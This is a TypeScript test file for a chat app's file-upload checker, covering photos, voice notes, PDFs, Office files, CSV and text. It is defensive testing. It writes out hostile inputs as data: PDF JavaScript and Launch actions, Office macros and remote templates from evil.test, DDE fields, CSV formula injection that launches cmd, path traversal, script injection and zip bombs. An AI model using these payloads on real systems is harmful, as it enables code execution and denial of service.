/** Slice 14.4a: what a chat file may be, by its own bytes, and how it is named (docs/PHASE_14.md). */
import { readFileSync } from "node:fs";
import { deflateSync } from "node:zlib";

import { describe, expect, it } from "vitest";

import {
  chatFileLabel,
  checkChosenDocument,
  cleanFileName,
  readChatFile,
  voiceTime,
} from "@/lib/chat-files";
import { packStoredZip } from "@/server/people/import/zip-guard";
import { zipFiles } from "@/server/reports/zip";
import { checkChatFile, checkSmallPhoto } from "@/server/chat/file-check";
import { checkInThread } from "@/server/chat/file-check-thread";

import { checkerModule, OUT } from "../../scripts/build-chat-checker.mjs";
import { jpeg, png, sound, webp } from "./fixtures/chat-files";

const bytes = (text: string) => new Uint8Array(Buffer.from(text, "latin1"));
const ok = (kind: "photo" | "document" | "voice", ext: string, b: Uint8Array) =>
  checkChatFile(kind, ext, b).ok;

describe("documents by name", () => {
  it.each([
    ["Rota.pdf", "pdf"],
    ["Site list.XLSX", "xlsx"],
    ["notes.txt", "txt"],
  ])("%s may be chosen", (name, ext) => {
    expect(checkChosenDocument({ name, size: 10 })).toMatchObject({ ok: true, ext });
  });

  it("says what to save an old Office file as", () => {
    const old = checkChosenDocument({ name: "Letter.doc", size: 10 });
    expect(old).toEqual({ ok: false, message: expect.stringContaining("save it as .docx") });
  });

  it.each([
    "a.html",
    "a.svg",
    "a.exe",
    "a.zip",
    "a.js",
    "a.docm",
    "a.xlsb",
    "a.pdf.exe",
    "a",
    ".pdf.scr",
  ])("%s is refused", (name) => expect(checkChosenDocument({ name, size: 10 }).ok).toBe(false));

  it("refuses an empty file and one over 10 MB", () => {
    expect(checkChosenDocument({ name: "a.pdf", size: 0 }).ok).toBe(false);
    expect(checkChosenDocument({ name: "a.pdf", size: 10 * 1024 * 1024 }).ok).toBe(true);
    expect(checkChosenDocument({ name: "a.pdf", size: 10 * 1024 * 1024 + 1 })).toEqual({
      ok: false,
      message: "That file is over 10 MB. Send a smaller copy, or split it in parts.",
    });
  });
});

describe("file names", () => {
  it.each([
    ["C:\\Users\\Ada\\Rota.pdf", "pdf", "Rota.pdf"],
    ["../../etc/passwd.txt", "txt", "passwd.txt"],
    ["\u202Efdp.exe.pdf", "pdf", "fdp.exe.pdf"],
    ["a\u200b\u0000\n b.csv", "csv", "a b.csv"],
    ['<img src=x onerror="1">.pdf', "pdf", "img src=x onerror=1.pdf"],
    ["...hidden.pdf", "pdf", "hidden.pdf"],
    [".pdf", "pdf", "Document.pdf"],
    ["Ọdún tuntun.pdf", "pdf", "Ọdún tuntun.pdf"],
    ["report.pdf", "docx", "report.pdf.docx"],
  ])("%j as %s is %j", (raw, ext, name) => expect(cleanFileName(raw, ext)).toBe(name));

  it("keeps the extension on a very long name", () => {
    const name = cleanFileName(`${"é".repeat(300)}.xlsx`, "xlsx");
    expect([...name]).toHaveLength(120);
    expect(name.endsWith(".xlsx")).toBe(true);
  });
});

describe("photos", () => {
  it("keeps the picture and drops where it was taken", () => {
    const exif = Buffer.concat([
      Buffer.from([0xff, 0xe1, 0, 30]),
      Buffer.from("Exif\0\0GPS 6.5244N 3.3792E!!!".padEnd(28).slice(0, 28), "latin1"),
    ]);
    const withPlace = new Uint8Array(Buffer.concat([jpeg.subarray(0, 2), exif, jpeg.subarray(2)]));
    const checked = checkChatFile("photo", "jpg", withPlace);
    if (!checked.ok) throw new Error("refused");
    expect(Buffer.from(checked.bytes).includes("GPS")).toBe(false);
    expect([checked.width, checked.height]).toEqual([32, 24]);
  });

  it("takes PNG and WebP", () => {
    expect(ok("photo", "png", png)).toBe(true);
    expect(ok("photo", "webp", webp)).toBe(true);
  });

  it("refuses anything that isn't the picture it was announced as", () => {
    expect(ok("photo", "png", jpeg)).toBe(false);
    expect(ok("photo", "jpg", bytes("<svg onload=alert(1)>"))).toBe(false);
    expect(ok("photo", "jpg", jpeg.subarray(0, jpeg.length - 40))).toBe(false);
    expect(ok("photo", "gif", bytes("GIF89a"))).toBe(false);
  });

  it("refuses a picture that says it is enormous", () => {
    const huge = Buffer.from(jpeg);
    const frame = huge.indexOf(Buffer.from([0xff, 0xc0]));
    huge.writeUInt16BE(65_000, frame + 5);
    huge.writeUInt16BE(65_000, frame + 7);
    expect(ok("photo", "jpg", new Uint8Array(huge))).toBe(false);
  });

  it("takes a small picture, and nothing else in its place", () => {
    expect(checkSmallPhoto(webp)?.ext).toBe("webp");
    expect(checkSmallPhoto(bytes("%PDF-1.7"))).toBeNull();
    expect(checkSmallPhoto(new Uint8Array(65_537))).toBeNull();
  });
});

describe("voice notes", () => {
  it("takes sound from both kinds of recorder", () => {
    expect(ok("voice", "m4a", sound.m4a)).toBe(true);
    expect(ok("voice", "m4a", sound.fragmented)).toBe(true);
    expect(ok("voice", "webm", sound.webm)).toBe(true);
  });

  it("refuses a film, and one kind named as the other", () => {
    expect(ok("voice", "m4a", sound.film)).toBe(false);
    expect(ok("voice", "webm", sound.filmWebm)).toBe(false);
    expect(ok("voice", "webm", sound.m4a)).toBe(false);
    expect(ok("voice", "m4a", sound.webm)).toBe(false);
  });

  it("refuses something hidden behind the sound", () => {
    const joined = Buffer.concat([sound.m4a, Buffer.from("<script>alert(1)</script>")]);
    expect(ok("voice", "m4a", new Uint8Array(joined))).toBe(false);
  });
});

const pdf = (body: string) => bytes(`%PDF-1.7\n${body}\ntrailer <</Root 1 0 R>>\n%%EOF`);

describe("PDF", () => {
  const packed = (objects: string) => {
    const data = deflateSync(Buffer.from(objects)).toString("latin1");
    return pdf(
      `5 0 obj <</Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length ${data.length}>>\nstream\n${data}\nendstream endobj`,
    );
  };

  it("takes a plain one, whatever its pictures hold", () => {
    expect(
      ok("document", "pdf", pdf("1 0 obj <</Type /Catalog /OpenAction [2 0 R /Fit]>> endobj")),
    ).toBe(true);
    expect(
      ok(
        "document",
        "pdf",
        pdf("1 0 obj <</Length 14>>\nstream\nx /JS y /Launched\nendstream endobj"),
      ),
    ).toBe(true);
    expect(ok("document", "pdf", packed("1 0 <</Type /Catalog>>"))).toBe(true);
  });

  it.each([
    "<</S /JavaScript /JS (app.alert(1))>>",
    "<</S /J#61vaScript>>",
    "<</S /Launch /F (cmd.exe)>>",
    "<</Type /EmbeddedFile>>",
    "<</Subtype /RichMedia>>",
    "<</AcroForm <</XFA 3 0 R>>>>",
  ])("refuses %s, packed or not", (object) => {
    expect(ok("document", "pdf", pdf(`1 0 obj ${object} endobj`))).toBe(false);
    expect(ok("document", "pdf", packed(`1 0 ${object}`))).toBe(false);
  });

  it("refuses a locked one and says why", () => {
    expect(checkChatFile("document", "pdf", pdf("<</Encrypt 9 0 R>>"))).toEqual({
      ok: false,
      message: expect.stringContaining("password"),
    });
  });

  it("refuses one cut short, and another file named .pdf", () => {
    expect(ok("document", "pdf", bytes("%PDF-1.7\n1 0 obj"))).toBe(false);
    expect(ok("document", "pdf", bytes("MZ\u0090 %PDF-1.7 %%EOF"))).toBe(false);
  });
});

const MAIN = {
  docx: "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
  xlsx: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
  pptx: "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml",
};
const MAIN_PART = {
  docx: "word/document.xml",
  xlsx: "xl/workbook.xml",
  pptx: "ppt/presentation.xml",
};
function office(
  ext: keyof typeof MAIN,
  parts: Record<string, string | Uint8Array> = {},
  type: string = MAIN[ext],
) {
  const all = {
    "[Content_Types].xml": `<Types><Override PartName="/${MAIN_PART[ext]}" ContentType="${type}"/></Types>`,
    ...parts,
  };
  return packStoredZip(
    new Map(
      Object.entries(all).map(([n, c]) => [
        n,
        typeof c === "string" ? new Uint8Array(Buffer.from(c)) : c,
      ]),
    ),
  );
}
/** A clean Excel file whose sheet unpacks to this many bytes from a few KB. */
function deflatedOffice(size: number): Uint8Array {
  const packed = zipFiles(
    [
      {
        name: "zContent_Typesz.xml",
        content: `<Types><Override PartName="/xl/workbook.xml" ContentType="${MAIN.xlsx}"/></Types>`,
      },
      { name: "sheet.xml", content: new Uint8Array(size) },
    ],
    "2026-12-23",
  );
  // The name an Office file needs has brackets, which our own zips never do.
  const text = Buffer.from(packed).toString("latin1");
  return new Uint8Array(
    Buffer.from(text.replaceAll("zContent_Typesz", "[Content_Types]"), "latin1"),
  );
}
const rel = (type: string, target: string, mode = 'TargetMode="External"') =>
  `<Relationships><Relationship Id="r1" Type="http://x/relationships/${type}" Target="${target}" ${mode}/></Relationships>`;

describe("Word, Excel and PowerPoint", () => {
  it("takes plain ones, ordinary links, a chart's table and printer settings", () => {
    expect(
      ok(
        "document",
        "docx",
        office("docx", {
          "word/_rels/document.xml.rels": rel("hyperlink", "https://example.com/import"),
        }),
      ),
    ).toBe(true);
    expect(
      ok(
        "document",
        "docx",
        office("docx", {
          "word/document.xml": '<w:instrText> HYPERLINK "https://a.test/link" </w:instrText>',
        }),
      ),
    ).toBe(true);
    expect(
      ok(
        "document",
        "xlsx",
        office("xlsx", {
          "xl/printerSettings/printerSettings1.bin": "x",
          "xl/externalLinks/_rels/externalLink1.xml.rels": rel("externalLinkPath", "Other.xlsx"),
        }),
      ),
    ).toBe(true);
    expect(
      ok("document", "pptx", office("pptx", { "ppt/embeddings/Sheet1.xlsx": office("xlsx") })),
    ).toBe(true);
  });

  it.each<[string, Record<string, string | Uint8Array>]>([
    ["a macro", { "word/vbaProject.bin": "x" }],
    ["a renamed macro", { "word/media/a.bin": "x" }],
    ["ActiveX", { "word/activeX/activeX1.xml": "x" }],
    ["an OLE object", { "word/embeddings/oleObject1.bin": "x" }],
    ["another kind of file inside", { "word/embeddings/tool.pdf": "x" }],
    ["a program", { "word/media/run.exe": "x" }],
    ["a web page inside", { "word/afchunk.html": "<html>" }],
    [
      "a macro in the file inside",
      { "word/embeddings/a.xlsx": office("xlsx", { "xl/vbaProject.bin": "x" }) },
    ],
    [
      "a template from outside",
      { "word/_rels/settings.xml.rels": rel("attachedTemplate", "https://evil.test/a.dotm") },
    ],
    [
      "a picture from outside",
      { "word/_rels/document.xml.rels": rel("image", "https://evil.test/a.png") },
    ],
    [
      "a target written in codes",
      {
        "word/_rels/document.xml.rels": rel(
          "image",
          "https://evil.test/a",
          'TargetMode="&#x45;xternal"',
        ),
      },
    ],
    [
      "a prefixed element",
      {
        "word/_rels/document.xml.rels": rel("image", "//evil.test").replace(
          "<Relationship ",
          "<p:Relationship ",
        ),
      },
    ],
    ["a script link", { "word/_rels/document.xml.rels": rel("hyperlink", "javascript:alert(1)") }],
    [
      "entities of its own",
      {
        "word/_rels/document.xml.rels": `<!DOCTYPE a [<!ENTITY e "External">]>${rel("image", "x", 'TargetMode="&e;"')}`,
      },
    ],
    [
      "a DDE field in pieces",
      {
        "word/document.xml":
          "<w:instrText>DDE</w:instrText><w:instrText>AUTO c:\\cmd</w:instrText>",
      },
    ],
    [
      "a simple field",
      { "word/header1.xml": '<w:fldSimple w:instr="INCLUDEPICTURE http://evil.test/a"/>' },
    ],
  ])("refuses %s", (_, parts) => {
    const answer = checkChatFile("document", "docx", office("docx", parts));
    expect(answer).toMatchObject({ message: expect.stringContaining("holds a macro") });
  });

  it("refuses data connections and DDE links in Excel", () => {
    expect(ok("document", "xlsx", office("xlsx", { "xl/connections.xml": "<connections/>" }))).toBe(
      false,
    );
    expect(
      ok(
        "document",
        "xlsx",
        office("xlsx", {
          "xl/externalLinks/externalLink1.xml": "<externalLink><ddeLink/></externalLink>",
        }),
      ),
    ).toBe(false);
  });

  it("refuses a macro type, one kind named as another, and any other zip", () => {
    expect(
      ok(
        "document",
        "docx",
        office("docx", {}, "application/vnd.ms-word.document.macroEnabled.main+xml"),
      ),
    ).toBe(false);
    expect(ok("document", "docx", office("xlsx"))).toBe(false);
    expect(ok("document", "docx", packStoredZip(new Map([["a.txt", bytes("a")]])))).toBe(false);
    expect(ok("document", "docx", bytes("\u00d0\u00cf\u0011\u00e0 old"))).toBe(false);
  });

  it("refuses one that unpacks to far too much", () => {
    const bomb = office("docx", { "word/document.xml": "a" });
    // The size each part says it has is read before anything is unpacked.
    const b = Buffer.from(bomb);
    for (
      let i = b.indexOf("PK\u0001\u0002", 0, "latin1");
      i >= 0;
      i = b.indexOf("PK\u0001\u0002", i + 4, "latin1")
    )
      b.writeUInt32LE(300 * 1024 * 1024, i + 24);
    expect(checkChatFile("document", "docx", new Uint8Array(b))).toEqual({
      ok: false,
      message: expect.stringContaining("unpacks"),
    });
  });
});

/** The reviewer's examples (security review of 770db82), each accepted before it. */
describe("ways round the check", () => {
  const flate = (text: string) => deflateSync(Buffer.from(text, "latin1")).toString("latin1");
  const script = "<</S/JavaScript/JS(app.alert(1))>>";
  const stream = (dict: string, data: string, word = "stream\n") =>
    `5 0 obj <<${dict}>>\n${word}${data}\nendstream endobj`;
  const objects = "/N 1 /First 4 /Filter/FlateDecode";

  it.each<[string, string]>([
    ["a comment that says stream", `%stream\n1 0 obj ${script} endobj\n%endstream`],
    ["a script inside a picture's bytes", stream("/Length 9", `x 1 0 obj ${script} endobj`)],
    [
      "a space after the word stream",
      stream(`/Type/ObjStm ${objects}`, flate(`1 0 ${script}`), "stream \n"),
    ],
    ["packed objects without their type", stream(objects, flate(`1 0 ${script}`))],
    [
      "a comment inside what is said",
      stream(`/N 1 /First 4 %>>stream\n/Filter/FlateDecode`, flate(`1 0 ${script}`)),
    ],
    [
      "the first object given elsewhere",
      stream("/N 1 /First 9 0 R /Filter/FlateDecode", flate(`1 0 ${script}`)),
    ],
    ["a predictor", stream(`${objects} /DecodeParms<</Predictor 12>>`, flate("anything"))],
    ["two filters", stream("/N 1 /First 4 /Filter[/ASCIIHexDecode/FlateDecode]", "00>")],
    [
      "one cut short after a false end",
      stream(objects, `${flate(`1 0 ${"x".repeat(500)}${script}`).slice(0, 20)}\nendstream`),
    ],
    ["a short name among packed objects", stream(objects, flate("1 0 <</S/Any/JS(x)>>"))],
    ["a form that sends itself", "1 0 obj <</S/Submit#46orm>> endobj"],
    ["a sound that runs a script", "1 0 obj <</S/Rendition/JS(x)>> endobj"],
  ])("PDF: %s", (_, body) => expect(ok("document", "pdf", pdf(body))).toBe(false));

  it("PDF: an outline before a colour profile is no reason to refuse", () => {
    const body = `1 0 obj <</Type/Outlines /First 5 0 R /Last 6 0 R>> endobj\n${stream("/N 3 /Filter/FlateDecode", flate("a colour profile"))}\n${stream("/Filter/DCTDecode /DecodeParms<</ColorTransform 0>>", "\u00ff\u00d8 picture")}`;
    expect(ok("document", "pdf", pdf(body))).toBe(true);
  });

  const outside = (name: string) =>
    `<${name}s><${name} Id="a" Type="http://x/attachedTemplate" Target="https://evil.test/a.dotm" TargetMode="External"/></${name}s>`;
  it.each<[string, Record<string, string | Uint8Array>]>([
    [
      "a prefix of 41 letters",
      { "word/_rels/settings.xml.rels": outside(`${"p".repeat(41)}:Relationship`) },
    ],
    ["a prefix in other letters", { "word/_rels/settings.xml.rels": outside("ọ̀rọ̀:Relationship") }],
    [
      "a field in a part elsewhere",
      { "extra/story.xml": "<w:instrText>DDEAUTO c:\\cmd</w:instrText>" },
    ],
    ["a field in deeper folders", { "word/a/b/c.xml": "<ọ:instrText>DDE x</ọ:instrText>" }],
    [
      "a file inside that isn't where it says",
      { "word/_rels/document.xml.rels": rel("package", "media/tool.dat", "") },
    ],
    [
      "another way of writing letters",
      { "word/header1.xml": '<?xml version="1.0" encoding="UTF-7"?><a/>' },
    ],
  ])("Word: %s", (_, parts) => {
    expect(checkChatFile("document", "docx", office("docx", parts))).toMatchObject({
      message: expect.stringContaining("holds a macro"),
    });
  });

  it("Word: the main part somewhere else, or twice", () => {
    const types = (...parts: string[]) => ({
      "[Content_Types].xml": `<Types>${parts.map((p) => `<Override PartName="${p}" ContentType="${MAIN.docx}"/>`).join("")}</Types>`,
    });
    expect(ok("document", "docx", office("docx", types("/word/document.xml")))).toBe(true);
    expect(ok("document", "docx", office("docx", types("/other/document.xml")))).toBe(false);
    expect(
      ok("document", "docx", office("docx", types("/word/document.xml", "/word/two.xml"))),
    ).toBe(false);
  });

  it("Excel: a link to another workbook only where it is read", () => {
    const links = (target: string) =>
      office("xlsx", { "xl/_rels/workbook.xml.rels": rel("externalLink", target, "") });
    expect(ok("document", "xlsx", links("externalLinks/externalLink1.xml"))).toBe(true);
    expect(ok("document", "xlsx", links("/hidden/link.xml"))).toBe(false);
  });

  it("PowerPoint: a chart's table is one that was checked", () => {
    const parts = {
      "ppt/charts/_rels/chart1.xml.rels": rel("package", "../embeddings/Sheet1.xlsx", ""),
      "ppt/embeddings/Sheet1.xlsx": office("xlsx"),
    };
    expect(ok("document", "pptx", office("pptx", parts))).toBe(true);
  });

  it("CSV: a cell that starts a program", () => {
    for (const cell of [
      "=cmd|'/c calc'!A0",
      "\"=cmd|' /c a,b'!A0\"",
      " @SUM(1)|x!y",
      "-cmd|'/c calc'!A1",
      "+cmd|' /c calc'!A1",
    ]) {
      expect(ok("document", "csv", bytes(`Name,Site\nAda,${cell}\n`)), cell).toBe(false);
      expect(ok("document", "csv", bytes(`${cell}\n`)), cell).toBe(false);
    }
    for (const line of ["a|b|c!", "=SUM(A1:A3),b", "-5|x!", "+2348012345678|Ada!", "=A1\nb|c!"]) {
      expect(ok("document", "csv", bytes(`${line}\n`)), line).toBe(true);
    }
  });
});

describe("a voice note and nothing beside it", () => {
  const box = (type: string, body: string) => {
    const b = Buffer.alloc(8 + body.length);
    b.writeUInt32BE(b.length, 0);
    b.write(type + body, 4, "latin1");
    return b;
  };
  const words = (checked: ReturnType<typeof checkChatFile>) =>
    checked.ok ? Buffer.from(checked.bytes).toString("latin1") : "refused";

  it("MP4: what a recorder may add is blanked, and nothing moves", () => {
    for (const type of ["free", "skip", "udta", "uuid", "meta"]) {
      const with_ = new Uint8Array(Buffer.concat([sound.m4a, box(type, "+06.5244+003.3792/")]));
      const checked = checkChatFile("voice", "m4a", with_);
      expect(words(checked), type).not.toContain("+06.5244");
      expect(checked.ok && checked.bytes.length, type).toBe(with_.length);
    }
  });

  it("MP4: anything else is refused", () => {
    for (const type of ["emsg", "abcd", "moov"]) {
      expect(
        ok("voice", "m4a", new Uint8Array(Buffer.concat([sound.m4a, box(type, "x")]))),
        type,
      ).toBe(false);
    }
  });

  it("WebM: tags and titles are blanked, attachments and what follows are refused", () => {
    const b = Buffer.from(sound.webm);
    // The segment made one of unknown length, as a browser records it, so parts can be added.
    const at = b.indexOf(Buffer.from([0x18, 0x53, 0x80, 0x67])) + 4;
    b.fill(0xff, at, at + 8);
    b[at] = 0x01;
    const tags = Buffer.concat([
      Buffer.from([0x12, 0x54, 0xc3, 0x67, 0x92]),
      Buffer.from("+06.5244+003.3792/"),
    ]);
    const tagged = checkChatFile("voice", "webm", new Uint8Array(Buffer.concat([b, tags])));
    expect(tagged.ok).toBe(true);
    expect(words(tagged)).not.toMatch(/\+06|Lavf/);
    const attached = Buffer.concat([b, Buffer.from([0x19, 0x41, 0xa4, 0x69, 0x81, 0x00])]);
    expect(ok("voice", "webm", new Uint8Array(attached))).toBe(false);
    expect(ok("voice", "webm", new Uint8Array(Buffer.concat([b, Buffer.from("<script>")])))).toBe(
      false,
    );
    expect(
      ok("voice", "webm", new Uint8Array(Buffer.concat([Buffer.from(sound.webm), tags]))),
    ).toBe(false);
  });
});

/** At the full limits, in the thread the server uses: quickly, in little memory, and never accepted. */
describe("files made to keep the server busy", () => {
  const MB = 1024 * 1024;
  const fill = (piece: string, size: number) =>
    Buffer.from(piece.repeat(Math.ceil(size / piece.length)).slice(0, size), "latin1");
  const packedOffice = (parts: [string, Buffer][]) => {
    // Our own zips never hold a folder or a bracket: the names are put in afterwards.
    const names = parts.map(([name], i) => ({ name, stand: `z${i}`.padEnd(name.length, "z") }));
    const zip = zipFiles(
      [
        {
          name: "zContent_Typesz.xml",
          content: `<Types><Override PartName="/word/document.xml" ContentType="${MAIN.docx}"/></Types>`,
        },
        ...parts.map(([, content], i) => ({ name: names[i]!.stand, content })),
      ],
      "2026-12-23",
    );
    const b = Buffer.from(zip);
    for (const { name, stand } of [
      ...names,
      { name: "[Content_Types].xml", stand: "zContent_Typesz.xml" },
    ]) {
      for (let at = b.indexOf(stand); at >= 0; at = b.indexOf(stand, at + 1))
        b.write(name, at, "latin1");
    }
    return new Uint8Array(b);
  };
  const packedPdf = (unpacked: Buffer) => {
    const data = deflateSync(unpacked).toString("latin1");
    return pdf(
      `5 0 obj <</Type/ObjStm /N 1 /First 4 /Filter/FlateDecode>>\nstream\n${data}\nendstream endobj`,
    );
  };

  const cases: [string, "pdf" | "docx" | "csv" | "webm", () => Uint8Array][] = [
    ["a PDF of nothing but names", "pdf", () => packedPdf(fill("/a", 59 * MB))],
    ["one just under what may be unpacked", "pdf", () => packedPdf(fill("/a ", 19.9 * MB))],
    ["one in the open", "pdf", () => pdf(fill("/N/First ", 9.9 * MB).toString("latin1"))],
    ["one of nothing but streams", "pdf", () => pdf(fill("stream\n", 9.9 * MB).toString("latin1"))],
    [
      "one of comments that say stream",
      "pdf",
      () => pdf(fill("%>>stream\n", 9.9 * MB).toString("latin1")),
    ],
    [
      "Word with three great lists of links",
      "docx",
      () =>
        packedOffice(
          ["a", "b", "c"].map((n) => [
            `word/_rels/${n}.xml.rels`,
            fill('<Relationship a="b"/>', 59 * MB),
          ]),
        ),
    ],
    [
      "tags that never end",
      "docx",
      () => packedOffice([["word/a.xml", fill("<instrText ", 9.9 * MB)]]),
    ],
    [
      "a tag of attributes",
      "docx",
      () =>
        packedOffice([
          ["word/a.xml", Buffer.concat([Buffer.from("<fldSimple "), fill('a="b" ', 9.9 * MB)])],
        ]),
    ],
    [
      "one endless word in a tag",
      "docx",
      () =>
        packedOffice([
          ["word/a.xml", Buffer.concat([Buffer.from("<fldSimple "), fill("a", 9.9 * MB)])],
        ]),
    ],
    [
      "quotes that never close",
      "docx",
      () => packedOffice([["word/a.xml", fill("<fldSimple a='", 9.9 * MB)]]),
    ],
    [
      "one that unpacks to 1 GB",
      "docx",
      () =>
        packedOffice(
          Array.from(
            { length: 5 },
            (_, i) => [`word/media/${i}.png`, Buffer.alloc(200 * MB)] as [string, Buffer],
          ),
        ),
    ],
    ["a sheet of bars", "csv", () => new Uint8Array(fill("=|", 9.9 * MB))],
  ];
  const harmless = new Set([
    "one just under what may be unpacked",
    "one in the open",
    "a sheet of bars",
  ]);
  it.each(cases)("%s", { timeout: 60_000 }, async (name, ext, make) => {
    const file = make();
    const peak = process.resourceUsage().maxRSS;
    const begun = performance.now();
    const answer = await checkInThread("document", ext, file);
    expect(performance.now() - begun).toBeLessThan(3_000);
    // In KB. The file itself, one copy of it, what is unpacked, and the thread.
    expect((process.resourceUsage().maxRSS - peak) / 1024).toBeLessThan(350);
    // Plain names, however many, and a sheet of bars hold nothing that runs: only the work is limited.
    expect(answer?.checked.ok).toBe(harmless.has(name));
  });

  it("files inside share one limit for what they unpack to", () => {
    const zeros = deflatedOffice(30 * MB);
    const parts = (n: number) =>
      Object.fromEntries(
        Array.from({ length: n }, (_, i) => [`word/embeddings/a${i}.xlsx`, zeros]),
      );
    expect(ok("document", "docx", office("docx", parts(2)))).toBe(true);
    expect(checkChatFile("document", "docx", office("docx", parts(4)))).toMatchObject({
      message: expect.stringContaining("unpacks"),
    });
  }, 20_000);
});

describe("the thread", () => {
  it("answers as the check does, the small photo with it", async () => {
    const photo = await checkInThread("photo", "jpg", jpeg, webp);
    expect(photo?.checked).toMatchObject({ ok: true, width: 32, height: 24 });
    expect(photo?.small?.ext).toBe("webp");
    const page = await checkInThread("document", "txt", bytes("<html>"));
    expect(page?.checked).toEqual(checkChatFile("document", "txt", bytes("<html>")));
  });

  it("stopped for taking too long means refused", async () => {
    const answer = await checkInThread("photo", "jpg", jpeg, null, 0);
    expect(answer?.checked).toMatchObject({
      ok: false,
      message: expect.stringContaining("too complicated"),
    });
  });

  it("two at once, a few wait, and more are asked to try again", async () => {
    const all = await Promise.all(
      Array.from({ length: 12 }, () => checkInThread("photo", "jpg", jpeg)),
    );
    expect(all.filter((a) => a === null)).toHaveLength(2);
    expect(all.filter((a) => a?.checked.ok)).toHaveLength(10);
    expect((await checkInThread("photo", "jpg", jpeg))?.checked.ok).toBe(true);
  });

  it("runs the check as it is written now: node scripts/build-chat-checker.mjs", () => {
    expect(readFileSync(OUT, "utf8")).toBe(checkerModule());
  });
});

describe("CSV and text", () => {
  it("takes words, in UTF-8 or as Windows writes them", () => {
    expect(ok("document", "csv", bytes("Name,Site\r\nAda,Ikeja"))).toBe(true);
    expect(ok("document", "txt", new Uint8Array(Buffer.from("\uFEFFẸ káàárọ̀")))).toBe(true);
    expect(ok("document", "txt", bytes("caf\u00e9"))).toBe(true);
  });
  it.each([
    "<html>",
    " \n<!DOCTYPE html>",
    "hello <script>1</script>",
    "#!/bin/sh",
    "MZ\u0090",
    "PK\u0003\u0004",
    "{\\rtf1",
    "a\u0000b",
    "%PDF-1.7",
    "@echo off",
  ])("refuses %j", (text) => expect(ok("document", "txt", bytes(text))).toBe(false));
});

describe("what a message says of a file", () => {
  it("labels each kind", () => {
    const base = { durationMs: null };
    expect(chatFileLabel({ ...base, kind: "photo", ext: "jpg" })).toBe("Photo");
    expect(chatFileLabel({ kind: "voice", ext: "m4a", durationMs: 42_400 })).toBe(
      "Voice note 0:42",
    );
    expect(chatFileLabel({ ...base, kind: "document", ext: "pdf" })).toBe("PDF document");
    expect(voiceTime(300_000)).toBe("5:00");
  });
  it("reads the database's answer, and nothing half there", () => {
    expect(readChatFile(null)).toBeNull();
    expect(readChatFile({ id: "a" })).toBeNull();
    expect(
      readChatFile({
        id: "a",
        kind: "photo",
        ext: "jpg",
        bytes: 5,
        small_bytes: 2,
        width: 1,
        height: 1,
      }),
    ).toMatchObject({ bytes: 5, smallBytes: 2, name: null });
  });
});
